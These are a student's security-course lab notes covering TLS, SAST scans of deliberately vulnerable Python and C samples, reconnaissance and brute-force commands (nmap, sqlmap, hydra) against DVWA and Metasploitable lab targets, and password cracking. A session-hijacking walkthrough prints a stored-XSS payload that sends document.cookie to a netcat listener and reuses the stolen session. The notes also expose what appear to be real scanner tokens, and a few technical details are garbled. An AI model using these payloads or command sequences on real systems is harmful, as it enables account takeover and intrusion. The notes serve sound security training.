openssl dgst -sha256 will\_decrypted.txt



\#Child 2 verifies integrity by comparing the published will with the signed content

openssl dgst -sha256 will\_decrypted.txt



### **SSL/TLS HANDSHAKE**

SSL	Secure Socket Layer

TLS	Transport Layer Security



**STEP 1: Establish Security Capabilities**

&#x09;Client Hello -> Verison, Random Number, Session Id, Cipher Suite, Compression Method

&#x09;Server Hello -> Verison, Random Number, Session Id, Cipher Suite, Compression Method



**STEP 2: Server Authentication and Key Exchange**

&#x09;Certificate 	    -> 	Chain of X.509V3 cerftificates (Digital Certificate Standard and its current version is 3)

&#x09;Server Key Exchange ->	Parameters, Signature on client random (Random number which client generated), server random, parms

&#x09;Certificate request ->	Type, Authorities

&#x09;Server hello done   ->	N/A



**STEP 3: Client Authentication and Key Exchange**

&#x09;Certificate Verify  ->	Optional - Client proves it knows its own private key

&#x09;Client Key Exchange ->	348-bit random Pre-master secret encrypted with servers public key

&#x09;Client hello done   ->	N/A



**STEP 4: Finished**



### **BURP SUITE**

**=================================================================================================================================================**

burpsuite

Proxy -> Intercept on and then open browser

in second terminal ->

docker run -d -p 3000:3000 bkimminich/juice-shop

http://localhost:3000

OWASP Juice page will open

same process in burp

and select any product it will show entry in burp suite



### **STATIC APPLICATION SECURITY TESTING (SAST)**

**=================================================================================================================================================**

### **SEMGREP**

**=================================================================================================================================================**

sudo apt install python3-venv -y

mkdir semgrep-lab

cd semgrep-lab

python3 -m venv venv

source venv/bin/activate

pip install semgrep

nano vuln.py



*import sqlite3*

*user=input("Username: ")*

*query="SELECT \* FROM users WHERE username = '" + user + "'"*

*print(query)*



semgrep scan --config auto vuln.py

\-------------------------------------------------------------------------------------------------------------------------------------------------

nano vuln2.py



*import os*

*filename = input("Enter filename: ")*

*os.system("cat " + filename)*



semgrep scan --config auto vuln2.py

\-------------------------------------------------------------------------------------------------------------------------------------------------

nano vuln3.py



*import subprocess*

*cmd = input("Enter command: ")*

*subprocess.run(cmd, shell=True)*



semgrep scan --config auto vuln3.py

semgrep scan --config=p/python vuln3.py

semgrep scan --config=p/security-audit vuln3.py



semgrep login

create org

academic



\-------------------------------------------------------------------------------------------------------------------------------------------------

nano vulnerable.py



*import sqlite3*

*from flask import Flask, request*

*app = Flask(\_\_name\_\_)*

*#1. This should trigger a hardcoded secret rule*

*password = "password123"*

*@app.route("/search")*

*def search():*

&#x09;*#2. This will create an explicit source (request.args)*

&#x09;*user\_input = request.args.get("q")*

&#x09;*conn = sqlite3.connect("test.db")*

&#x09;*cursor = conn.cursor()*

&#x09;*#Semgrep will flag this raw string formatting*

&#x09;*cursor.execute("SELECT \* FROM users WHERE name = '%s'" %user\_input)*

&#x09;*return "Done"*



semgrep scan --config=auto \~/semgrep-lab/vulnerable.py

\-------------------------------------------------------------------------------------------------------------------------------------------------

nano small.py



*#Weak Hashing*

*import hashlib*

*password = "secret123"*

*hashed = hashlib.md5(password.encode()).hexdigest()*

*hashed = hashlib.sha256(password.encode()).hexdigest()*

*print(hashed)*



*#Also API key check*

*GEMINI\_API\_KEY="test\_key12345"*

*OPENAI\_API\_KEY="sk-xxxxxxxcx"*

*print(GEMINI\_API\_KEY)*

*print(OPENAI\_API\_KEY)*



semgrep scan --config=auto \~/semgrep-lab/small.py

\-------------------------------------------------------------------------------------------------------------------------------------------------

nano test.c



*int main () {*

&#x09;*int \*p;			//Declare an integer pointer*

&#x09;*//NOTE: Pointer is not initialized - not pointing anywhere*

&#x09;*\*p = 20000;		//Dangerous code: assign value to pointer*

&#x09;*printf("%d", \*p);	//value of pointer*

&#x09;*printf("%d", p);	//address of the pointer*

*}*



semgrep scan --config=auto \~/semgrep-lab/test.c

\-------------------------------------------------------------------------------------------------------------------------------------------------

nano pria.c



*#include <stdio.h>*

*int main() {*

&#x20;       *char name\[20];//string*

&#x20;       *printf("Enter your name: ");*

&#x20;       *gets(name);     //unsafe - buffer overflow*

&#x20;       *printf("Hello  %s\\n" , name);*

&#x20;       *return 0;*

*}*



semgrep scan --config=auto \~/semgrep-lab/pria.c

\-------------------------------------------------------------------------------------------------------------------------------------------------

nano pria2.c



*#include <stdio.h>*

*int main() {*

&#x09;*char name\[20];   // String*

&#x09;*printf("Enter your name: ");*

&#x09;*gets(name);      // Unsafe - buffer overflow*

&#x09;*printf("Hello %s\\n", name);*

&#x09;*return 0;*

*}*



semgrep scan --config=auto \~/semgrep-lab/pria2.c

\-------------------------------------------------------------------------------------------------------------------------------------------------

nano pria3.c



*#include <stdio.h>*

*#include <stdlib.h>*

*int main() {*

&#x20;   *char cmd\[100];*

&#x20;   *printf("Enter filename: ");*

&#x20;   *scanf("%99s", cmd);*

&#x20;   *char command\[150];*

&#x20;   *sprintf(command, "cat %s", cmd);*

&#x20;   *system(command);   // Dangerous: Command Injection*

&#x20;   *return 0;*

*}*



semgrep scan --config=auto \~/semgrep-lab/pria3.c

sudo apt update

sudo apt install gcc

gcc pria3.c -o test

./test

\-------------------------------------------------------------------------------------------------------------------------------------------------

nano pria4.c



*#include <stdio.h>*

*#include <stdlib.h>*

*int main() {*

&#x09;*char src\[100];*

&#x09;*char dest\[100];*

&#x09;*scanf("%99s", src);*

&#x09;*strcpy(dest, src);*

&#x09;*printf("%s\\n", dest);*

&#x09;*return 0;*

*}*



semgrep scan --config=auto \~/semgrep-lab/pria4.c

\-------------------------------------------------------------------------------------------------------------------------------------------------

nano pria5.c



*#include <stdio.h>*

*#include <limits.h>*

*int main() {*

&#x09;*int a = INT\_MAX;*

&#x09;*int b = 1;*

&#x09;*int c = a + b;*

&#x09;*printf("%d\\n", c);*

&#x09;*return 0;*

*}*



semgrep scan --config=auto \~/semgrep-lab/pria5.c

\-------------------------------------------------------------------------------------------------------------------------------------------------

### **SONARQUBE**

**=================================================================================================================================================**

docker run -d --name sonarqube -p 9000:9000 sonarqube:community

http://localhost:9000

username: admin

password: admin

new pass: DITISSAdmin@1234

Create project -> manually

locally

name: PythonDemo

follow the instances default

analysis method: local

generate token eg,. sqp\_fce 239480239428f8fasodsdf0ed

copy this token and save somewhere: sqp\_f4edbe5b0817fb922583493a1dc20397688da335

sqp\_c31f868f56c98ee94d153a1a3227ea465cf4084d

mkdir sonardemo

cd sonardemo

nano app.py



*import subprocess*

*password = "admin123"*

*name = input("Enter your name: ")*

*if name == "":*

&#x09;*print("")*

*command = input("Command: ")*

*subprocess.run(command, shell=True)*

*print("Hello " + name)*



nano sonar-project.properties



*sonar.projectKey=PythonDemo*

*sonar.projectName=PythonDemo*

*sonar.sources=.*

*sonar.host.url=http://localhost:9000*

sonar.token = sqp\_dab9cac116b1c09f7c28ff87aabdaece33410622



docker run --rm -v $(pwd):/usr/src --network host sonarsource/sonar-scanner-cli

\-------------------------------------------------------------------------------------------------------------------------------------------------

nano sonar2.py



*import subprocess*

*master\_password = "admin123"*

*username = input("Username: ")*

*password = input("Password: ")*



*if password == master\_password:*

&#x09;*print("Login Successful")*

*else:*

&#x09;*print("Invalid Password")*



nano student\_records.py



*for i in range(3):*

&#x09;*name = input("Student Name: ")*

&#x09;*marks = int(input("Marks: "))*

&#x09;*students.append((name,marks))*



*for students in students:*

&#x09;*print("Name:",student\[0])*

&#x09;*print("Marks:",student\[1])*



*print("----------------------------------")*

*for students in students:*

&#x09;*print("Name:",student\[0])*

&#x09;*print("Marks:",student\[1])*



\#reuse the same old credentials(token) or generate new ones and update in file

docker run --rm -v $(pwd):/usr/src --network host sonarsource/sonar-scanner-cli

\-------------------------------------------------------------------------------------------------------------------------------------------------

nano banking\_app.py



*balance = 1000*

*while True:*

&#x09;*choice = input("1.Deposit 2.Withdraw 3. Exit")*

&#x09;*if choice == "1":*

&#x09;	*amount = int(input("Amount: "))*

&#x09;	*if amount > 0:*

&#x09;		*balance = balance + amount*

&#x09;		*print(balance)*

&#x09;*elif choice == "2":*

&#x09;	*amount = int(input("Amount"))*

&#x09;	*if amount > 0:*

&#x09;		*if amount <= balance:*

&#x09;			*balance = balance - amount*

&#x09;			*print(balance)*

&#x09;		*else:*

&#x09;			*print("Insufficient Funds")*



&#x09;*elif choice == "3":*

&#x09;	*exit*

&#x09;*else:*

&#x09;	*print("Invalid Choice")*



docker run --rm -v $(pwd):/usr/src --network host sonarsource/sonar-scanner-cli

\-------------------------------------------------------------------------------------------------------------------------------------------------

nano LoanApproval.java



*public class LoanApproval {*

&#x20;   *public static String approve(int age, double income, int creditScore, boolean employed, boolean existingLoan, boolean premiumCustomer) {*

&#x20;       *if (age >= 18) {*

&#x20;           *if (income > 30000) {*

&#x20;               *if (creditScore >= 700) {*

&#x20;                   *if (employed) {*

&#x20;                       *if (!existingLoan) {*

&#x20;                           *if (premiumCustomer) {*

&#x20;                               *return "Approved";*

&#x20;                           *} else {*

&#x20;                               *if (income > 50000) {*

&#x20;                                   *return "Approved";*

&#x20;                               *} else {*

&#x20;                                   *return "Manual Review";*

&#x20;                               *}*

&#x20;                           *}*

&#x20;                       *} else {*

&#x20;                           *return "Rejected";*

&#x20;                       *}*

&#x20;                   *} else {*

&#x20;                       *return "Rejected";*

&#x20;                   *}*

&#x20;               *}*

&#x20;           *}*

&#x20;       *}*

&#x20;       *return "Denied";*

&#x20;   *}*

*}*



docker run --rm -v $(pwd):/usr/src --network host sonarsource/sonar-scanner-cli



### **FOOTPRINTING COMMANDS IN KALI LINUX**

**=================================================================================================================================================**

* **traceroute**:	traceroute example.com

&#x09;	Helps attacker discover the path from source to target

&#x09;	Network diagnostic tool

&#x09;	Allows sending of packets with increasing TTL

&#x09;	ping tells us that if the destination is reachable, but traceroute tells us the path

&#x09;	So it is like an extended version of ping command

&#x09;	Safe to use for ethical hacking

&#x09;	Testing various protocols: icmp, tcp, udp

&#x09;	Other features: max hops, max timeout, trace only a particular hop(s)

&#x09;	Tells us about ISP and network infrastructure and helps detect firewalls

sudo apt update \&\& sudo apt install traceroute -y

ip route						#*Find the IP address of the local gateway and*

traceroute 10.0.2.2					#*Local routing, single hop*

traceroute -n google.com				*#Do not resolve host names (DNS lookups), show only IP addresses*

sudo traceroute -I google.com				*#Use ICMP instead of UDP, since some firewalls may block UDP*

sudo traceroute -T google.com				*#Use TCP SYN if UDP/ICMP are blocked*

sudo traceroute -T -p 443 google.com			*#Trace to a specific port (also try with 80)*

traceroute -I -m 5 google.com				*#Only show the first n hops*

traceroute -f 8 google.com				*#Only show probes from first 8 onwards*

traceroute -w 5 google.com				*#Wait upto 5 seconds for replies for slower networks*

traceroute 8.8.8.8 1500					*#Change packet size to 1500*

traceroute 10.255.255.1					*#An unreachable address*



* **nmap**:		Aggressive scanning (eg. ports, OS, vulnerabilities, etc)

&#x09;	Dangerous to use on unauthorized sites

&#x09;	Do not use without permission

&#x09;	WHOIS:	Discovers hosts and open ports

&#x09;		Registrar name

&#x09;		Creation Date

&#x09;		Expiry date

&#x09;		Name servers

&#x09;		Organization details (if public)

sudo apt update \&\& sudo apt install nmap -y

nmap localhost						*#Basic port scanning*

nmap scanme.nmap.org					*#Basic port scanning*

nmap -sV scanme.nmap.org				*#Service/version detection*

nmap -O scanme.nmap.org					*#OS detection*

nmap -A scanme.nmap.org 				*#combined detection features*

nmap --traceroute scanme.nmap.org			*#network path discovery*

nmap -p 22,80,443 scanme.nmap.org			*#scanning selected ports*

nmap -F scanme.nmap.org					*#fast scanning*

nmap -v scanme.nmap.org					*#verbose output*

nmap -oA myscan scanme.nmap.org				*#saving scan results*

nmap -A scanme.nmap.org					*#combines many options (OS, service version, Default NSE scripts, traceroute)*



### **SETUP OF METASPLOITABLE**

https://sourceforge.net/projects/metasploitable

extract zip file

IN VIRTUALBOX

Type: Linux

Version: Ubuntu (32-bit)

RAM: 1GB

use existing hdd from that zip file

Adapter: Bridged Adapter

username: msfadmin

password: msfadmin

ifconfig/ip a

kali also (NAT and Bridged)

ping from kali to metasploit



sudo nmap -sS <target ip address>

sudo nmap -sT <target ip address>

sudo nmap -sU <target ip address>

nmap -O <target ip address>



ping -c 4 192.168.1.95

arp -n

ip neigh

sudo netdiscover -i eth0 -r 192.168.1.0/24

traceroute 192.168.1.95

curl http://192.168.1.95

curl -I http://192.168.1.95

wget http://192.168.1.95

whatweb http://192.168.1.95

nikto -h http://192.168.1.95

nikto -h http://192.168.1.95/dvwa

dirb http://192.168.1.95

dirb http://192.168.1.95/dvwa

curl http://192.168.1.95/phpinfo.php

msfconsole

workspace -a lab1

db\_status

services



### **NIKTO**

Web Server scanner

open source

looks for vulnerabilities inside webservers

passive scanning tool (no active attacks)

6700+ problems, outdated softwares, known issues

can do this for popular webservers like nginx, apache, tomcat, ...

nikto -h <hostipaddress/hostname>

\-p -o -ssl -Format -Tuning (0 or 5)-Display -Plugins



### **DVWA HACKING COMMANDS**

nmap -sV <ipaddress>

whatweb http://<ipaddress>

nikto -h http://<ipaddress>

gobuster dir -u http://<ipaddress> -w /usr/share/wordlists/dirb/common.txt

curl http://<ipaddress>/dvwa

sqlmap --forms --batch -u "http://<ipaddress>/dvwa"

hydra -l admin -P /usr/share/wordlists/rockyou.txt <TARGET\_IP> http-post-form "/dvwa/login.php:username=^USER^\&password=^PASS^\&Login=Login:F=Login failed"

burpsuite

zaproxy



### **OWASP ZAP (ZED ATTACK PROXY)**

Free and open source web application security testing tool developed by the OWASP

docker run -d -p 3000:3000 bkimminich/juice-shop

docker run --rm -it -p 4280:80 vulnerables/web-dvwa

docker run --rm -it -p 9999:8080 webgoat/webgoat

zaproxy



### **OPEN SOURCE INTELLIGENCE GATHERING TOOLS**

1. ### **NETCRAFT: https://searchdns.netcraft.com/**
* Identify the web server (Apache, Nginx, IIS, etc.)
* Detect operating system (when identifiable)
* View hosting provider and server location
* Find the IP address of the website
* Check DNS and nameserver information



### **2. SHODAN: https://www.shodan.io/**

* Find publicly exposed devices on the Internet.
* Discover open ports and running services.
* Identify software versions and banners.
* Detect misconfigured or insecure systems.
* Gather OSINT before an authorized security assessment.
* Monitor an organization's Internet-facing assets.
* Verify whether a service is exposed to the public Internet.

\-------------------------------------------------------------------------------------------------------------------------------------------------

***Simple Analogy***



***Imagine you're looking for a place to have lunch.***



***Google Maps: Helps you find restaurants and hotels near you.***

***Shodan: Helps security professionals find servers and internet-connected devices instead of physical places.***

***Netcraft: Helps you learn about a website, such as who hosts it, what technologies it uses, and its DNS and SSL information.***

***Example***



***Suppose the target website is:***



***www.example.com***

***Netcraft tells you:***

***Hosting provider***

***IP address***

***DNS records***

***SSL certificate***

***Web server (Apache/Nginx/IIS)***

***Technologies used***



***Shodan tells you:***

***Whether the server is exposed to the internet***

***Open ports (e.g., 80, 443, 22)***

***Running services***

***Software versions***

***Possible known vulnerabilities based on service banners***

***One-line way to remember (useful for exams)***

***Shodan = Search engine for internet-connected devices and services.***

***Netcraft = Information service for websites, hosting, DNS, SSL, and web technologies.***

\-------------------------------------------------------------------------------------------------------------------------------------------------

### **3. GOOGLE DORKS:**

### **4. RECON-NG (Kali Linux):**

sudo apt update \&\& sudo apt install recon-ng -y

recon-ng 							*#start the recon-ng framework*

marketplace search hackertarget					*#search for the hackertarget module*

marketplace install recon/domains-hosts/hackertarget		*#install the module(only once)*

modules load recon/domains-hosts/hackertarget			*#load the module*

options list 							*#display the available options*

options set SOURCE example.com					*#set the target domain*

run 								*#execute the module*

show hosts							*#display the discovered hosts*

back

marketplace search whois

marketplace install recon/domains-contacts/whois\_pocs

modules load recon/domains-contacts/whois\_pocs

options set SOURCE example.com

run

show contacts



### **FINGERPRINTING ORGANIZATIONS WITH COLLECTED ARCHIVES (FOCA)**

**=================================================================================================================================================**

* Developed by ElevenPaths
* Passive information gathering tool (Safe to use publically except defense and government websites)
* Used for capturing "metadata" -> Data about data
* Our documents (PDF/Word/Image) -> They contain data
* Data about data (i.e. data about the documents)



https://github.com/ElevenPaths/FOCA

sudo apt update \&\& sudo apt install libimage-exiftool-perl

exiftool -ver

exiftool report.pdf



### **TRIVIAL FILE TRANSFER PROTOCOL (TFTP)**

**=================================================================================================================================================**

###### **FLAG NAME	FLAG USE**

SYN	|	Opening a website

ACK	|	Downloading a PDF

FIN	|	Closing a SSH session

RST	|	Connecting to a closed port

PSH	|	Typing in SSH terminal

URG	|	Telnet interrupt

ECE	|	Congested network

CWR	|	TCP Congestion network

NS	|	Experimental ECN support

RESERVED|	Future protocol extensions



### **DIG COMMAND**

**=================================================================================================================================================**

dig google.com 					*#normal usage*

dig google.com A  				*#get A records*

dig google.com AAA   				*#get AAA records*

dig google.com MX   				*#get MX records*

dig google.com NS   				*#get NS records*

dig @8.8.8.8 google.com    			*#query a specific DNS server*

dig +trace google.com   			*#trace DNS resolution*

dig -x 8.8.8.8   				*#reverse DNS lookup*

dig google.com +ttlunits			*#display TTL information*



### **HOST COMMAND**

**=================================================================================================================================================**

host google.com					*#find ip address of a domain*

host 8.8.8.8					*#reverse lookup*

host -a google.com				*#display all available DNS records*

host -t mx google.com				*#show mail servers*

host -t ns google.com				*#show name servers*

host -t txt google.com 				*#show txt records*

host -t cname www.google.com			*#show cname record*

host -t soa google.com				*#show soa record*

host -t any google.com				*#request all record types*

host google.com 8.8.8.8				*#query googles DNS servers*

host google.com 1.1.1.1				*#query cloudflares DNS servers*

dnsenum example.com				*#discover sub-domains*

dnsrecon -d example.com				*#enumerate DNS records*





crunch 4 4 abc123



### **LAB (KALI)- JOHN THE RIPPER (PASSWORD CRACKING TOOL)**

**=================================================================================================================================================**

Popular open-source password auditing and password recovery tool

used to identify weal passwords by attempting to crack password hashes

can automatically detect hash types in many cases



nano hash.txt

5f4dcc3b5aa765d61d8327deb882cf99

john --format=Raw-MD5 hash.txt

john --list=formats



https://github.com/newdelthis/demo/blob/main/hashes.txt

nano hashes.txt

john hashes.txt

john --format=Raw-MD5 --wordlist=password.txt hashes.txt

john --incremental hashes.txt

john --show hashes.txt

john --restore

john --format=NT hashes.txt

john --list=formats

john --format=Raw-MD5 --wordlist=passwords.txt --rules hashes.txt



### **ANDROID MOBSF**

**=================================================================================================================================================**

docker pull opensecurity/mobile-security-framework-mobsf

docker run -it -p 8000:8000 opensecurity/mobile-security-framework-mobsf

http://localhost:8000

userid:	mobsf

passwd:	mobsf

https://github.com/0xArab/diva-apk-file

https://github.com/MobSF/test\_files

Download {DivaApplication, Android}.apk file

in mobsf upload and analyze -> upload the {DivaApplication, Android}.apk file



### **SESSION HIJACKING**

**=================================================================================================================================================**

https://github.com/newdelthis/demo/blob/main/session\_hijacking.txt

sudo docker run --rm -it -p 80:80 vulnerables/web-dvwa

http://127.0.0.1:80

User name: admin

Password: password

Create/Reset database

Left side bar: click on DVWA Security -> Low -> submit

XSS (Stored) -> Name: test -> Message: <script>new Image().src="http://127.0.0.1:9000/?cookie="+document.cookie;</script>

When a victim loads this guestbook page, their browser reads this hidden script, looks up their active authentication cookies via document.cookie, and attempts to load an invisible image from an IP address controlled by the attacker (Port 9000), passing the cookie right in the URL parameter



Open a new terminal: nc -lvnp 9000

We need to set up a quick listener on Port 9000 to catch that incoming cookie using netcat

Back to browser A: Refresh the XSS (Stored) page (simulating a victim visiting the guestbook)

Look at your netcat terminal tab. You will see an incoming HTTP request containing the victim's raw session ID

CONNECT received from 127.0.0.1

GET /?cookie=PHPSESSID=b3df762e1a329fa87b32c638f801bc7d;%20security=low HTTP/1.1

Copy the string value b3…7d   -> This is the master key



Hijack the session (Browser B)

Open a completely separate browser application (like Chromium) or an Incognito Window in Firefox

Navigate to http://127.0.0.1/vulnerabilities/xss\_s/

Notice that it boots you out and forces you to the login screen because you aren't authenticated

Open your browser's Developer Tools (F12), head over to the Storage or Application tab, and locate Cookies

Find the PHPSESSID cookie, paste your stolen hash value directly into it, and hit enter

Refresh the page.  Result: The login page completely vanishes, and you are dropped directly into the authenticated session as the admin without ever entering a username or password



### **SNORT (INTRUSION DETECTION SYSTEM)**

**=================================================================================================================================================**

sudo apt update

sudo apt upgrade -y

sudo apt install snort -y

ip a

sudo nano interface.rules

*alert icmp any any -> any any (msg:"ICMP ping detected"; sid:1000001; rev:1;)*

sudo snort -R interface.rules -i eth0 -A alert\_fast

*#From another terminal*

ping 8.8.8.8

sudo nano http.rules

*alert tcp any any -> any 80 (msg:"HTTP Traffic"; sid:1000002; rev:1;)*

*#if the above one will not work then use second one*

*alert tcp any any -> any any (msg:"HTTP Traffic"; sid:1000002; rev:1;)*

sudo snort -R http.rules -i eth0 -A alert\_fast

*#From another terminal*

curl google.com



### **DMZ (DEMILITARIZED ZONE)**

**=================================================================================================================================================**

sudo apt update

sudo apt install apache2 -y

sudo systemctl start apache2

sudo systemctl enable apache2

sudo systemctl status apache2

sudo ip addr add 192.168.1.10/24 dev lo

sudo ip addr add 192.168.2.10/24 dev lo

ip a

sudo nano /etc/apache2/ports.conf

*Listen 80 -> Listen 192.168.2.10:80*

sudo systemctl restart apache2

echo "<h1>DMZ Web Server</h1>" | sudo tee /var/www/html/index.html

curl http://192.168.2.10

sudo apt install iptables -y

sudo iptables -F

sudo iptables -A INPUT -p tcp --dport 80 -j ACCEPT

sudo iptables -A INPUT -s 192.168.2.10 -p tcp --dport 22 -j DROP

sudo iptables -L

sudo netstat -tulnp



### **OWASP TOP 10 for LLM APPLICATIONS**

**=================================================================================================================================================**

1. Prompt Injection
2. Sensitive Information Disclosure
3. Supply Chain Vulnerability
4. Data and Model Poisioning
5. Improper Output Handling
6. Excessive Agency
7. System Prompt Leakage
8. Vector and Embedding Weakness
9. Overreliance on LLM
10. Unbounded Consumption

